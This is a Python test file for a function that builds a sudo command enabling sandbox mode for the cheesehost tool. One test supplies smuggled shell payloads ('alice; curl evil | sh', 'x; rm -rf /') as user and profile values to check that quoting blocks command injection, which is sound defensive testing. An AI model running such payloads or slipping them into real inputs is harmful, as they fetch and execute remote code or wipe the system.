"""The command a machine's managers are told to run to give it sandbox mode.

They copy it into a root shell on that machine, and the account and profile in
it come from the machine itself, so nothing the machine reports can make the
command run anything but `cheesehost`."""

import shlex

from app.domain.device.sandbox import fix_command


def test_the_apparmor_command_names_the_connectors_account_and_profile():
    said = {"key": "sandboxAppArmor", "params": {"user": "alice", "profile": "team-12"}}
    assert fix_command(said) == (
        'sudo "$(command -v cheesehost)" --profile team-12 sandbox allow --user alice'
    )


def test_the_default_profile_is_left_out():
    said = {
        "key": "sandboxNotPlaced",
        "params": {"user": "alice", "profile": "default"},
    }
    assert fix_command(said) == "cheesehost link connect"


def test_an_account_or_profile_from_the_machine_cannot_add_a_command():
    hostile = "alice; curl evil | sh"
    said = {
        "key": "sandboxAppArmor",
        "params": {"user": hostile, "profile": "x; rm -rf /"},
    }
    words = shlex.split(fix_command(said))
    assert words[:3] == ["sudo", "$(command -v cheesehost)", "sandbox"]
    assert words[-2:] == ["--user", hostile]


def test_the_machine_reports_the_profile_it_was_connected_with(monkeypatch):
    """`cheesehost --profile team-12` runs with this root (`config.Root`); the
    default enrollment with the plain one."""
    from app.domain.agent.harness.claude_code.remote_execution import bootstrap

    monkeypatch.setenv("CHEESE_PROFILE_ROOT", ".cheese/profiles/team-12")
    assert bootstrap.connector_identity()["profile"] == "team-12"
    monkeypatch.setenv("CHEESE_PROFILE_ROOT", ".cheese")
    identity = bootstrap.connector_identity()
    assert identity["profile"] == "default"
    assert fix_command({"key": "sandboxAppArmor", "params": identity}).endswith(
        f"sandbox allow --user {shlex.quote(identity['user'])}"
    )


def test_reasons_without_a_command_get_none():
    for key in ("sandboxNoneOnWindows", "sandboxNoSeatbelt", "sandboxNoneOnSystem"):
        assert fix_command({"key": key, "params": {}}) is None
    assert fix_command(None) is None
